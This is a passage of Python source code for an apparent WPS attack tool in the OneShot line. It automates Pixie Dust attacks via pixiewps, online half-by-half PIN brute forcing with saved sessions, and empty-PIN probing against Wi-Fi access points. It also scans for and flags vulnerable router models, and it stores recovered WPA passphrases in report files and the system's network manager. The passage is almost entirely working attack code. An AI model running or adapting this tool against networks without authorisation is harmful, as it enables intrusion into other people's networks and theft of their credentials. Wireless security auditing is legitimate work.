                                     stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
        # Waiting for wpa_supplicant control interface initialization
        while True:
            ret = self.wpas.poll()
            if ret is not None and ret != 0:
                raise ValueError('wpa_supplicant returned an error: ' + self.wpas.communicate()[0])
            if os.path.exists(self.wpas_ctrl_path):
                break
            time.sleep(.1)

    def sendOnly(self, command):
        """Sends command to wpa_supplicant"""
        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)

    def sendAndReceive(self, command):
        """Sends command to wpa_supplicant and returns the reply"""
        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)
        (b, address) = self.retsock.recvfrom(4096)
        inmsg = b.decode('utf-8', errors='replace')
        return inmsg

    @staticmethod
    def _explain_wpas_not_ok_status(command: str, respond: str):
        if command.startswith(('WPS_REG', 'WPS_PBC')):
            if respond == 'UNKNOWN COMMAND':
                return (f'{err} It looks like your wpa_supplicant is compiled without WPS protocol support. '
                        'Please build wpa_supplicant with WPS support ("CONFIG_WPS=y")')
        return f'{err} Something went wrong — check out debug log'

    def __handle_wpas(self, pixiemode=False, pbc_mode=False, verbose=None):
        if not verbose:
            verbose = self.print_debug
        line = self.wpas.stdout.readline()
        if not line:
            self.wpas.wait()
            return False
        line = line.rstrip('\n')

        if verbose:
            sys.stderr.write(line + '\n')

        if line.startswith('WPS: '):
            if 'Building Message M' in line:
                n = int(line.split('Building Message M')[1].replace('D', ''))
                self.connection_status.last_m_message = n
                print(info + ' Sending WPS Message M{}…'.format(n))
            elif 'Received M' in line:
                n = int(line.split('Received M')[1])
                self.connection_status.last_m_message = n
                print(info + ' Received WPS Message M{}'.format(n))
                if n == 5:
                    print(f'{ok} The first half of the PIN is valid')
            elif 'Received WSC_NACK' in line:
                self.connection_status.status = 'WSC_NACK'
                if pixiemode:
                    # In Pixie Dust mode the PIN is intentionally a dummy value —
                    # WSC NACK at M4 is EXPECTED and means we've successfully captured
                    # the AP's E-Hash1/E-Hash2 crypto material.  This is NOT a failure.
                    print(f'{info} Received WSC NACK (Pixie Dust: crypto data captured — this is normal)')
                else:
                    print(f'{info} Received WSC NACK')
                    print(f'{err} Error: wrong PIN code')
            elif 'Enrollee Nonce' in line and 'hexdump' in line:
                self.pixie_creds.e_nonce = get_hex(line)
                assert(len(self.pixie_creds.e_nonce) == 16*2)
                if pixiemode:
                    print(p_status + ' E-Nonce: {}'.format(self.pixie_creds.e_nonce))
            elif 'DH own Public Key' in line and 'hexdump' in line:
                self.pixie_creds.pkr = get_hex(line)
                assert(len(self.pixie_creds.pkr) == 192*2)
                if pixiemode:
                    print(p_status + ' PKR: {}'.format(self.pixie_creds.pkr))
            elif 'DH peer Public Key' in line and 'hexdump' in line:
                self.pixie_creds.pke = get_hex(line)
                assert(len(self.pixie_creds.pke) == 192*2)
                if pixiemode:
                    print(p_status + ' PKE: {}'.format(self.pixie_creds.pke))
            elif 'AuthKey' in line and 'hexdump' in line:
                self.pixie_creds.authkey = get_hex(line)
                assert(len(self.pixie_creds.authkey) == 32*2)
                if pixiemode:
                    print(p_status + ' AuthKey: {}'.format(self.pixie_creds.authkey))
            elif 'E-Hash1' in line and 'hexdump' in line:
                self.pixie_creds.e_hash1 = get_hex(line)
                assert(len(self.pixie_creds.e_hash1) == 32*2)
                if pixiemode:
                    print(p_status + ' E-Hash1: {}'.format(self.pixie_creds.e_hash1))
            elif 'E-Hash2' in line and 'hexdump' in line:
                self.pixie_creds.e_hash2 = get_hex(line)
                assert(len(self.pixie_creds.e_hash2) == 32*2)
                if pixiemode:
                    print(p_status + ' E-Hash2: {}'.format(self.pixie_creds.e_hash2))
            elif 'Network Key' in line and 'hexdump' in line:
                self.connection_status.status = 'GOT_PSK'
                self.connection_status.wpa_psk = bytes.fromhex(get_hex(line)).decode('utf-8', errors='replace')
        elif ': State: ' in line:
            if '-> SCANNING' in line:
                self.connection_status.status = 'scanning'
                print(f'{info} Scanning…')
        elif ('WPS-FAIL' in line) and (self.connection_status.status != ''):
            # Bug fix: don't abort pixiemode early before collecting all M-messages
            # (need at least M4 to have E-Hash1/E-Hash2 for Pixie Dust)
            if not pixiemode or self.connection_status.last_m_message >= 4:
                self.connection_status.status = 'WPS_FAIL'
                print(f'{err} wpa_supplicant returned WPS-FAIL')
#        elif 'NL80211_CMD_DEL_STATION' in line:
#            print("[!] Unexpected interference — kill NetworkManager/wpa_supplicant!")
        elif 'Trying to authenticate with' in line:
            self.connection_status.status = 'authenticating'
            if 'SSID' in line:
                try:
                    self.connection_status.essid = codecs.decode("'".join(line.split("'")[1:-1]), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
                except Exception:
                    self.connection_status.essid = ''
            print(f'{info} Authenticating…')
        elif 'Authentication response' in line:
            print(f'{ok} Authenticated')
        elif 'Trying to associate with' in line:
            self.connection_status.status = 'associating'
            if 'SSID' in line:
                try:
                    self.connection_status.essid = codecs.decode("'".join(line.split("'")[1:-1]), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
                except Exception:
                    self.connection_status.essid = ''
            print(f'{info} Associating with AP…')
        elif ('Associated with' in line) and (self.interface in line):
            bssid = line.split()[-1].upper()
            if self.connection_status.essid:
                print(ok + ' Associated with {} (ESSID: {}) '.format(bssid, self.connection_status.essid))
            else:
                print(ok + ' Associated with {}'.format(bssid))
        elif 'EAPOL: txStart' in line:
            self.connection_status.status = 'eapol_start'
            print(f'{info} Sending EAPOL Start…')
        elif 'EAP entering state IDENTITY' in line:
            print(f'{info} Received Identity Request')
        elif 'using real identity' in line:
            print(f'{info} Sending Identity Response…')
        elif pbc_mode and ('selected BSS ' in line):
            bssid = line.split('selected BSS ')[-1].split()[0].upper()
            self.connection_status.bssid = bssid
            print(info + ' Selected AP: {}'.format(bssid))

        return True

    def __runPixiewps(self, showcmd=False, full_range=False):
        print(f"{info} Running Pixiewps…")
        cmd = self.pixie_creds.get_pixie_cmd(full_range)
        if showcmd:
            print(cmd)
        r = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=sys.stdout, encoding='utf-8', errors='replace')
        print(r.stdout)
        if r.returncode == 0:
            lines = r.stdout.splitlines()
            for line in lines:
                if ('[+]' in line) and ('WPS pin' in line):
                    pin = line.split(':')[-1].strip()
                    if pin == '<empty>':
                        pin = "''"
                    return pin

        # Detect "might be vulnerable" — AP needs --force (brute-force wider seed range).
        # Auto-retry once with --force so the user doesn't have to know about this flag.
        stdout_lower = r.stdout.lower()
        might_vulnerable = ('might' in stdout_lower and 'vulnerable' in stdout_lower)
        if might_vulnerable and not full_range:
            print(f'{warn} AP /might be/ vulnerable — auto-retrying Pixiewps with --force …')
            force_cmd = self.pixie_creds.get_pixie_cmd(full_range=True)
            print(f'{info} {force_cmd}')
            r2 = subprocess.run(force_cmd, shell=True, stdout=subprocess.PIPE,
                                stderr=sys.stdout, encoding='utf-8', errors='replace')
            print(r2.stdout)
            if r2.returncode == 0:
                for line in r2.stdout.splitlines():
                    if ('[+]' in line) and ('WPS pin' in line):
                        pin = line.split(':')[-1].strip()
                        if pin == '<empty>':
                            pin = "''"
                        return pin
            # Still no PIN — give the user the exact command to retry manually with fresh data
            print(f'{warn} Pixiewps could not crack the PIN even with --force.')
            print(f'{info} The AP\'s nonces may have changed. Re-run -K to collect fresh'
                  f' handshake data, then try again.')
            print(f'{info} Manual retry command (paste after fresh data collection):')
            print(f'    {force_cmd}')

        return False

    def __credentialPrint(self, wps_pin=None, wpa_psk=None, essid=None):
        print(f"\n{green}{'='*50}{reset}")
        print(f"{ok} {cyan}WPS PIN:{reset} {white}{wps_pin}{reset}")
        print(f"{ok} {cyan}WPA PSK:{reset} {white}{wpa_psk}{reset}")
        print(f"{ok} {cyan}AP SSID:{reset} {white}{essid}{reset}")
        print(f"{green}{'='*50}{reset}\n")
        save_entry(
            ssid=essid,
            pin=wps_pin,
            psk=wpa_psk
        )

    def __saveResult(self, bssid, essid, wps_pin, wpa_psk):
        if not os.path.exists(self.reports_dir):
            os.makedirs(self.reports_dir)
        # Normalise BSSID to uppercase so it matches WiFiScanner's stored-lookup
        bssid = bssid.strip().upper()
        filename = self.reports_dir + 'stored'
        dateStr = datetime.now().strftime("%d.%m.%Y %H:%M")
        with open(filename + '.txt', 'a', encoding='utf-8') as file:
            file.write('{}\nBSSID: {}\nESSID: {}\nWPS PIN: {}\nWPA PSK: {}\n\n'.format(
                        dateStr, bssid, essid, wps_pin, wpa_psk
                    )
            )
        writeTableHeader = not os.path.isfile(filename + '.csv')
        with open(filename + '.csv', 'a', newline='', encoding='utf-8') as file:
            csvWriter = csv.writer(file, delimiter=';', quoting=csv.QUOTE_ALL)
            if writeTableHeader:
                csvWriter.writerow(['Date', 'BSSID', 'ESSID', 'WPS PIN', 'WPA PSK'])
            csvWriter.writerow([dateStr, bssid, essid, wps_pin, wpa_psk])
        print(f'{info} Credentials saved to {filename}.txt, {filename}.csv')

    def __savePin(self, bssid, pin):
        filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
        with open(filename, 'w') as file:
            file.write(pin)
        print(info +' PIN saved in {}'.format(filename))

    def __prompt_wpspin(self, bssid):
        pins = self.generator.getSuggested(bssid)
        log.debug('__prompt_wpspin: %d PINs for %s', len(pins), bssid)
        if len(pins) > 1:
            print(f'{info} PINs generated for {bssid}:')
            print('{:<3} {:<12} {:<}'.format('#', 'PIN', 'Name'))
            for i, entry in enumerate(pins):
                number = '{})'.format(i + 1)
                # NULL PIN (empty string) is a real attack — display it clearly
                display_pin = entry['pin'] if entry['pin'] != '' else '(empty)'
                line = '{:<3} {:<12} {:<}'.format(number, display_pin, entry['name'])
                print(line)
            while True:
                pinNo = input(f'{ask} Select the PIN: ')
                try:
                    choice = int(pinNo)
                    if choice in range(1, len(pins) + 1):
                        pin = pins[choice - 1]['pin']
                    else:
                        raise IndexError
                except (ValueError, IndexError):
                    print(f'{err} Invalid number — enter 1 to {len(pins)}')
                else:
                    break
        elif len(pins) == 1:
            entry = pins[0]
            display_pin = entry['pin'] if entry['pin'] != '' else '(empty)'
            print(info + ' The only probable PIN is selected: {} — {}'.format(
                entry['name'], display_pin))
            pin = entry['pin']
        else:
            log.debug('__prompt_wpspin: no suggested PINs for %s, prompting manual entry', bssid)
            return None
        log.debug('__prompt_wpspin: selected pin=%r for %s', pin, bssid)
        return pin

    def __wps_connection(self, bssid=None, pin=None, pixiemode=False, pbc_mode=False, verbose=None):
        if not verbose:
            verbose = self.print_debug
        self.pixie_creds.clear()
        self.connection_status.clear()
        self.wpas.stdout.read(300)   # Clean the pipe
        if pbc_mode:
            if bssid:
                print(f"{info} Starting WPS push button connection to {bssid}…")
                cmd = f'WPS_PBC {bssid}'
            else:
                print(f"{info} Starting WPS push button connection…")
                cmd = 'WPS_PBC'
        else:
            # NULL PIN is a valid attempt — display it clearly
            display_pin = repr(pin) if pin == '' else "'{}'".format(pin)
            print(f"{info} Trying PIN {display_pin}…")
            cmd = f'WPS_REG {bssid} {pin}'
        log.debug('__wps_connection: cmd=%r pixiemode=%s', cmd, pixiemode)
        r = self.sendAndReceive(cmd)
        if 'OK' not in r:
            self.connection_status.status = 'WPS_FAIL'
            log.warning('__wps_connection: cmd %r → not OK, response=%r', cmd, r)
            print(self._explain_wpas_not_ok_status(cmd, r))
            return False

        while True:
            res = self.__handle_wpas(pixiemode=pixiemode, pbc_mode=pbc_mode, verbose=verbose)
            if not res:
                break
            if self.connection_status.status == 'WSC_NACK':
                log.debug('__wps_connection: WSC_NACK received')
                break
            elif self.connection_status.status == 'GOT_PSK':
                log.info('__wps_connection: GOT_PSK — PIN %r accepted by %s', pin, bssid)
                break
            elif self.connection_status.status == 'WPS_FAIL':
                log.debug('__wps_connection: WPS_FAIL')
                break

        self.sendOnly('WPS_CANCEL')
        return False

    def single_connection(self, bssid=None, ssid=None, pin=None, pixiemode=False, pbc_mode=False, showpixiecmd=False,
                          pixieforce=False, store_pin_on_fail=False):
        log.info('single_connection: bssid=%s pin=%r pixiemode=%s pbc=%s',
                 bssid, pin, pixiemode, pbc_mode)
        if pin is None:
            if pixiemode:
                try:
                    # Try using the previously calculated PIN
                    filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
                    with open(filename, 'r') as file:
                        t_pin = file.readline().strip()
                        if input('[?] Use previously calculated PIN {}? [n/Y] '.format(t_pin)).lower() != 'n':
                            pin = t_pin
                            log.debug('single_connection: using saved pixie PIN=%r', pin)
                        else:
                            raise FileNotFoundError
                except FileNotFoundError:
                    pin = self.generator.getLikely(bssid) or '12345670'
                    log.debug('single_connection: getLikely PIN=%r', pin)
            elif not pbc_mode:
                # If not pixiemode, ask user to select a pin from the list
                pin = self.__prompt_wpspin(bssid) or '12345670'
                log.debug('single_connection: prompt selected PIN=%r', pin)
        log.info('single_connection: using PIN=%r for %s', pin, bssid)
        if pbc_mode:
            self.__wps_connection(bssid, pbc_mode=pbc_mode)
            bssid = self.connection_status.bssid
            pin = '<PBC mode>'
        elif store_pin_on_fail:
            try:
                self.__wps_connection(bssid, pin, pixiemode)
            except KeyboardInterrupt:
                print("\nAborting…")
                self.__savePin(bssid, pin)
                return False
        else:
            self.__wps_connection(bssid, pin, pixiemode)

        log.info('single_connection: result status=%s for %s',
                 self.connection_status.status, bssid)
        if self.connection_status.status == 'GOT_PSK':
            self.__credentialPrint(pin, self.connection_status.wpa_psk, self.connection_status.essid)
            if self.save_result:
                self.__saveResult(bssid, self.connection_status.essid, pin, self.connection_status.wpa_psk)
            # Save AP to system network manager if -s/--save was passed
            # Ref: https://github.com/chickendrop89/OneShot-Extended (collector.py)
            if self.save_network and self.connection_status.essid:
                self.__add_network_to_manager(bssid, self.connection_status.essid, self.connection_status.wpa_psk)
            if not pbc_mode:
                # Try to remove temporary PIN file
                filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
                try:
                    os.remove(filename)
                except FileNotFoundError:
                    pass
            return True
        elif pixiemode:
            if self.pixie_creds.got_all():
                pixiedust_pin = self.__runPixiewps(showpixiecmd, pixieforce)
                if pixiedust_pin:
                    return self.single_connection(bssid, pin=pixiedust_pin, pixiemode=False, store_pin_on_fail=True)
                # Pixiewps exhausted both standard and --force modes without finding a PIN.
                # Suggest collecting a completely fresh set of handshake data because the AP's
                # random nonces change on every new WPS session.
                print(f'{warn} Pixie Dust failed — this AP may not be vulnerable, or the')
                print(f'         nonce data has expired. Re-run with -K to try a fresh session.')
                return False
            else:
                # Diagnose exactly which fields are missing so the user knows why Pixie Dust
                # cannot proceed.  The most common causes are:
                #   • Handshake stopped before M4 → E-Hash1/E-Hash2 never sent by AP
                #   • wpa_supplicant debug output format mismatch → fields not parsed
                missing = []
                if not self.pixie_creds.pke:     missing.append('PKE (AP public key)')
                if not self.pixie_creds.pkr:     missing.append('PKR (our public key)')
                if not self.pixie_creds.e_nonce: missing.append('E-Nonce (AP nonce)')
                if not self.pixie_creds.authkey: missing.append('AuthKey')
                if not self.pixie_creds.e_hash1: missing.append('E-Hash1')
                if not self.pixie_creds.e_hash2: missing.append('E-Hash2')
                last_m = self.connection_status.last_m_message
                print(f'{err} Pixie Dust data incomplete — missing: {", ".join(missing)}')
                if last_m < 4:
                    print(f'{warn} Handshake only reached M{last_m}. '
                          f'E-Hash1/E-Hash2 are sent by the AP in M4 — '
                          f'the exchange must progress to at least M4 for Pixie Dust to work.')
                    print(f'{info} Possible causes: AP rate-limiting WPS, weak signal, or '
                          f'AP already locked. Try moving closer or waiting before retrying.')
                else:
                    print(f'{info} Handshake reached M{last_m}. Run with -v to see raw '
                          f'wpa_supplicant output and verify the missing fields were transmitted.')
                return False
        else:
            if store_pin_on_fail:
                # Saving Pixiewps calculated PIN if can't connect
                self.__savePin(bssid, pin)
            return False

    def __first_half_bruteforce(self, bssid, f_half, delay=None):
        """
        @f_half — 4-character string
        """
        checksum = self.generator.checksum
        while int(f_half) < 10000:
            t = int(f_half + '000')
            pin = '{}000{}'.format(f_half, checksum(t))
            self.single_connection(bssid, pin)
            if self.connection_status.isFirstHalfValid():
                print(f'{ok} First half found')
                return f_half
            elif self.connection_status.status == 'WPS_FAIL':
                print(f'{err} WPS transaction failed, re-trying last pin')
                return self.__first_half_bruteforce(bssid, f_half)
            f_half = str(int(f_half) + 1).zfill(4)
            self.bruteforce.registerAttempt(f_half)
            if delay:
                time.sleep(delay)
        print(f'{err} First half not found')
        return False

    def __second_half_bruteforce(self, bssid, f_half, s_half, delay=None):
        """
        @f_half — 4-character string
        @s_half — 3-character string
        """
        checksum = self.generator.checksum
        while int(s_half) < 1000:
            t = int(f_half + s_half)
            pin = '{}{}{}'.format(f_half, s_half, checksum(t))
            self.single_connection(bssid, pin)
            if self.connection_status.last_m_message > 6:
                return pin
            elif self.connection_status.status == 'WPS_FAIL':
                print(f'{err} WPS transaction failed, re-trying last pin')
                return self.__second_half_bruteforce(bssid, f_half, s_half)
            s_half = str(int(s_half) + 1).zfill(3)
            self.bruteforce.registerAttempt(f_half + s_half)
            if delay:
                time.sleep(delay)
        return False

    def smart_bruteforce(self, bssid, start_pin=None, delay=None):
        log.info('smart_bruteforce: starting for bssid=%s start_pin=%r delay=%s',
                 bssid, start_pin, delay)
        # ── NULL PIN probe ────────────────────────────────────────────────────
        # Try empty-string PIN first; some routers (Huawei HG, ZTE HG, Realtek)
        # accept a blank WPS PIN. Must run BEFORE the half-by-half loop.
        # Ref: https://github.com/chickendrop89/OneShot-Extended (companion.py)
        print(f'{info} Probing NULL PIN first…')
        log.debug('smart_bruteforce: probing NULL PIN for %s', bssid)
        self.single_connection(bssid, pin='')
        if self.connection_status.status == 'GOT_PSK':
            log.info('smart_bruteforce: NULL PIN succeeded for %s', bssid)
            return
        log.debug('smart_bruteforce: NULL PIN did not succeed, status=%s',
                  self.connection_status.status)
        # ─────────────────────────────────────────────────────────────────────

        if (not start_pin) or (len(start_pin) < 4):
            # Trying to restore previous session
            try:
                filename = self.sessions_dir + '{}.run'.format(bssid.replace(':', '').upper())
                with open(filename, 'r') as file:
                    if input('[?] Restore previous session for {}? [n/Y] '.format(bssid)).lower() != 'n':
                        mask = file.readline().strip()
                        log.info('smart_bruteforce: restored session mask=%r', mask)
                    else:
                        raise FileNotFoundError
            except FileNotFoundError:
                mask = '0000'
        else:
            mask = start_pin[:7]

        log.info('smart_bruteforce: starting half-by-half loop, mask=%r', mask)
        try:
            self.bruteforce = BruteforceStatus()
            self.bruteforce.mask = mask
            if len(mask) == 4:
                f_half = self.__first_half_bruteforce(bssid, mask, delay)
                log.debug('smart_bruteforce: first half result=%r', f_half)
                if f_half and (self.connection_status.status != 'GOT_PSK'):
                    self.__second_half_bruteforce(bssid, f_half, '001', delay)
            elif len(mask) == 7:
                f_half = mask[:4]
                s_half = mask[4:]
                log.debug('smart_bruteforce: resuming second half f=%s s=%s', f_half, s_half)
                self.__second_half_bruteforce(bssid, f_half, s_half, delay)
            raise KeyboardInterrupt
        except KeyboardInterrupt:
            print("\nAborting…")
            filename = self.sessions_dir + '{}.run'.format(bssid.replace(':', '').upper())
            with open(filename, 'w') as file:
                file.write(self.bruteforce.mask)
            print('[i] Session saved in {}'.format(filename))
            log.info('smart_bruteforce: session saved, mask=%r', self.bruteforce.mask)
            if args.loop:
                raise KeyboardInterrupt

    def __add_network_to_manager(self, bssid, essid, wpa_psk):
        """Save the AP credentials to the system's Network Manager (nmcli or Android).
        Ref: https://github.com/chickendrop89/OneShot-Extended (collector.py)
        """
        from shutil import which
        if isAndroid():
            android_cmd = [
                'cmd', '-w', 'wifi', 'connect-network', essid,
                'wpa2', wpa_psk, '-b', bssid
            ]
            try:
                android_network = AndroidNetwork()
                android_network.enableWifi(force_enable=True, whisper=True)
                subprocess.run(android_cmd, check=True)
                print(f'{ok} AP saved to Android network manager')
            except subprocess.CalledProcessError as e:
                print(f'{err} Failed to save AP to Android network manager: {e}')
        elif which('nmcli'):
            nmcli_cmd = [
                'nmcli', 'connection', 'add',
                'type', 'wifi',
                'con-name', essid,
                'ssid', essid,
                'wifi-sec.psk', wpa_psk,
                'wifi-sec.key-mgmt', 'wpa-psk'
            ]
            try:
                subprocess.run(nmcli_cmd, check=True)
                print(f'{ok} AP saved to NetworkManager')
            except subprocess.CalledProcessError as e:
                print(f'{err} Failed to save AP to NetworkManager: {e}')
        else:
            print(f'{warn} No supported network manager found (nmcli not installed)')

    def cleanup(self):
        """ Cleanup method to close resources and remove temporary files. """
        try:
            if hasattr(self, 'retsock') and self.retsock:
                self.retsock.close()
            if hasattr(self, 'wpas') and self.wpas:
                self.wpas.terminate()
            if os.path.exists(self.res_socket_file):
                os.remove(self.res_socket_file)
            if os.path.exists(self.tempdir):
                shutil.rmtree(self.tempdir, ignore_errors=True)
            if os.path.exists(self.tempconf):
                os.remove(self.tempconf)
        except Exception as e:
            print(f"Error during cleanup: {e}")

    def __del__(self):
        pass


class WiFiScanner:
    """docstring for WiFiScanner"""
    def __init__(self, interface, vuln_list=None):
        self.interface = interface
        self.vuln_list = vuln_list

        reports_dir = os.path.dirname(os.path.realpath(__file__)) + '/reports/'
        reports_fname = reports_dir + 'stored.csv'
        # Ensure the reports/ directory exists so first-run save works
        if not os.path.exists(reports_dir):
            try:
                os.makedirs(reports_dir)
            except OSError:
                pass
        try:
            with open(reports_fname, 'r', newline='', encoding='utf-8', errors='replace') as file:
                csvReader = csv.reader(file, delimiter=';', quoting=csv.QUOTE_ALL)
                # Skip header row
                next(csvReader)
                self.stored = []
                for row in csvReader:
                    if len(row) >= 3:
                        self.stored.append(
                            (
                                row[1].strip().upper(),   # BSSID normalised to uppercase
                                row[2]                    # ESSID
                            )
                        )
        except (FileNotFoundError, StopIteration):
            self.stored = []

    def iw_scanner(self) -> Dict[int, dict]:
        """Parsing iw scan results"""
        def handle_network(line, result, networks):
            networks.append(
                    {
                        'Security type': 'Unknown',
                        'WPS': False,
                        'WPS locked': False,
                        'Model': '',
                        'Model number': '',
                        'Device name': '',
                        'ESSID': '',
                        'Level': 0,     # default in case signal line is missing/malformed
                     }
                )
            networks[-1]['BSSID'] = result.group(1).upper()

        def handle_essid(line, result, networks):
            try:
                d = result.group(1)
                networks[-1]['ESSID'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                networks[-1]['ESSID'] = ''

        def handle_level(line, result, networks):
            networks[-1]['Level'] = int(float(result.group(1)))

        def handle_securityType(line, result, networks):
            sec = networks[-1]['Security type']
            if result.group(1) == 'capability':
                if 'Privacy' in result.group(2):
                    sec = 'WEP'
                else:
                    sec = 'Open'
            elif sec == 'WEP':
                if result.group(1) == 'RSN':
                    sec = 'WPA2'
                elif result.group(1) == 'WPA':
                    sec = 'WPA'
            elif sec == 'WPA':
                if result.group(1) == 'RSN':
                    sec = 'WPA/WPA2'
            elif sec == 'WPA2':
                if result.group(1) == 'WPA':
                    sec = 'WPA/WPA2'
            # WPA3 (SAE) indication
            # Ref: https://github.com/chickendrop89/OneShot-Extended (scanner.py)
            if result.group(1) == 'RSN' and 'SAE' in line:
                sec = 'WPA3' if sec in ('Unknown', 'WEP', 'Open') else sec + '/WPA3'
            networks[-1]['Security type'] = sec

        def handle_wps(line, result, networks):
            # WPS field stores the version string, e.g. '1.0' or '2.0'
            networks[-1]['WPS'] = result.group(1)

        def handle_wpsLocked(line, result, networks):
            try:
                flag = int(result.group(1), 16)
            except ValueError:
                flag = 0
            if flag:
                networks[-1]['WPS locked'] = True

        def handle_model(line, result, networks):
            d = result.group(1)
            networks[-1]['Model'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')

        def handle_modelNumber(line, result, networks):
            d = result.group(1)
            networks[-1]['Model number'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')

        def handle_deviceName(line, result, networks):
            d = result.group(1)
            networks[-1]['Device name'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')

        cmd = 'iw dev {} scan'.format(self.interface)
        proc = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                              stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
        lines = proc.stdout.splitlines()
        networks = []
        matchers = {
            re.compile(r'BSS (\S+)( )?\(on \w+\)'): handle_network,
            re.compile(r'SSID: (.*)'): handle_essid,
            re.compile(r'signal: ([+-]?([0-9]*[.])?[0-9]+) dBm'): handle_level,
            re.compile(r'(capability): (.+)'): handle_securityType,
            re.compile(r'(RSN):\t [*] Version: (\d+)'): handle_securityType,
            re.compile(r'(WPA):\t [*] Version: (\d+)'): handle_securityType,
            re.compile(r'WPS:\t [*] Version: (([0-9]*[.])?[0-9]+)'): handle_wps,
            re.compile(r'\s*[*]\s+AP setup locked:\s*(0x[0-9a-fA-F]+)'): handle_wpsLocked,
            re.compile(r' [*] Model: (.*)'): handle_model,
            re.compile(r' [*] Model Number: (.*)'): handle_modelNumber,
            re.compile(r' [*] Device name: (.*)'): handle_deviceName
        }

        for line in lines:
            if line.startswith('command failed:'):
                print(f'{err} Error: {line}')
                return False
            line = line.strip('\t')
            for regexp, handler in matchers.items():
                res = re.match(regexp, line)
                if res:
                    handler(line, res, networks)

        # Filtering non-WPS networks
        networks = list(filter(lambda x: bool(x['WPS']), networks))
        if not networks:
            return False

        # Sorting by signal level
        networks.sort(key=lambda x: x['Level'], reverse=True)

        # Putting a list of networks in a dictionary, where each key is a network number in list of networks
        network_list = {(i + 1): network for i, network in enumerate(networks)}

        # Printing scanning results as table
        def truncateStr(s, length, postfix='…'):
            """
            Truncate string with the specified length
            @s — input string
            @length — length of output string
            """
            if len(s) > length:
                k = length - len(postfix)
                s = s[:k] + postfix
            return s

        def colored(text, color=None):
            """Returns colored text"""
            colors = {
                'green':      '\033[92m',
                'dark_green': '\033[32m',
                'red':        '\033[91m',
                'yellow':     '\033[93m',
                'cyan':       '\033[96m',
            }
            if color and color in colors:
                return '{}{}\033[00m'.format(colors[color], text)
            return text

        if self.vuln_list:
            print('Network marks: {1} {0} {2} {0} {3} {0} {4}'.format(
                '|',
                colored('Possibly vulnerable', color='green'),
                colored('WPS locked', color='red'),
                colored('Already stored', color='yellow'),
                colored('WPS 1.0 (high risk)', color='dark_green'),
            ))
        print('Networks list:')
        print('{:<4} {:<18} {:<25} {:<8} {:<4} {:<5} {:<27} {:<}'.format(
            '#', 'BSSID', 'ESSID', 'Sec.', 'PWR', 'Ver.', 'WSC device name', 'WSC model'))

        network_list_items = list(network_list.items())
        if args.reverse_scan:
            network_list_items = network_list_items[::-1]

        # Pre-build a lowercase set of all vuln DB entries for fast, case-insensitive lookup
        vuln_set_lower = {v.strip().lower() for v in self.vuln_list} if self.vuln_list else set()

        for n, network in network_list_items:
            number = f'{n}| '
            model_str    = network['Model'].strip()
            model_num    = network['Model number'].strip()
            device_name  = network['Device name'].strip()
            # Build the combined model string that most vuln DB entries use
            model_combined = '{} {}'.format(model_str, model_num).strip()

            essid      = truncateStr(network['ESSID'], 25)
            deviceDisp = truncateStr(device_name, 27)
            # WPS field stores the version string the AP actually advertised
            wps_ver = network['WPS'] if network.get('WPS') else '?'

            line = '{:<4} {:<18} {:<25} {:<8} {:<4} {:<5} {:<27} {:<}'.format(
                number, network['BSSID'], essid,
                network['Security type'], network['Level'],
                wps_ver, deviceDisp, model_combined
            )

            # ── Vulnerability check (case-insensitive, multi-strategy) ───────────
            # Try every sensible combination so we catch APs that advertise their
            # model in different field arrangements.
            def _in_vuln(s):
                return bool(s) and s.lower() in vuln_set_lower

            is_vuln = vuln_set_lower and any([
                _in_vuln(model_combined),          # "Archer C2 1.0"
                _in_vuln(model_str),               # "Archer C2"
                _in_vuln(device_name),             # Device name field
                _in_vuln('{} {}'.format(device_name, model_num).strip()),  # device+number
            ])
            # ─────────────────────────────────────────────────────────────────────

            # BSSID is stored uppercase; normalise network BSSID for comparison
            bssid_norm = network['BSSID'].upper()
            if (bssid_norm, network['ESSID']) in self.stored:
                print(colored(line, color='yellow'))    # already cracked
            elif network['WPS locked']:
                print(colored(line, color='red'))       # WPS locked by AP
            elif is_vuln:
                print(colored(line, color='green'))     # in vuln DB — Pixie Dust likely
            elif wps_ver == '1.0':
                # WPS 1.0 advertised by AP → bruteforce has higher success rate
                # Ref: https://github.com/chickendrop89/OneShot-Extended (scanner.py)
                print(colored(line, color='dark_green'))
            else:
                print(line)

        return network_list

    def prompt_network(self, clear=True) -> str:
        """Scan for WPS networks and let the user select a target.
        Clears the terminal and shows the banner before every scan (matching
        the original upstream behaviour).  Pass clear=False to skip the clear.
        """
        rescan = True
        networks = {}
        while True:
            if rescan:
                os.system('clear')
                print(_load_banner())
                networks = self.iw_scanner()
                rescan = False
                if not networks:
                    print(f'{err} No WPS networks found.')
                    inp = input(f'{ask} Press Enter to scan again, or type "exit" to quit: ').strip().lower()
                    if inp == 'exit':
                        return
                    rescan = True
                    continue
            try:
                networkNo = input(f'{ask} Select target (press Enter to refresh): ')
                if networkNo.lower() in ('r', '0', ''):
                    rescan = True
                    continue
                elif int(networkNo) in networks.keys():
                    net = networks[int(networkNo)]
                    return net['BSSID'], net.get('ESSID', '')
                else:
                    raise IndexError
            except Exception:
                print(f'{err} Invalid number')


def ifaceUp(iface, down=False):
    action = 'down' if down else 'up'
    cmd = ['ip', 'link', 'set', iface, action]
    res = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, encoding='utf-8')
    output = res.stdout.strip()
    # RF-Kill handling: auto-unblock if interface is blocked by rfkill
    # Ref: https://github.com/chickendrop89/OneShot-Extended (utils.py)
    if not isAndroid() and 'RF-kill' in output:
        print(f'{warn} RF-kill is blocking the interface, attempting to unblock…')
        try:
            subprocess.run(['rfkill', 'unblock', 'wifi'], check=True)
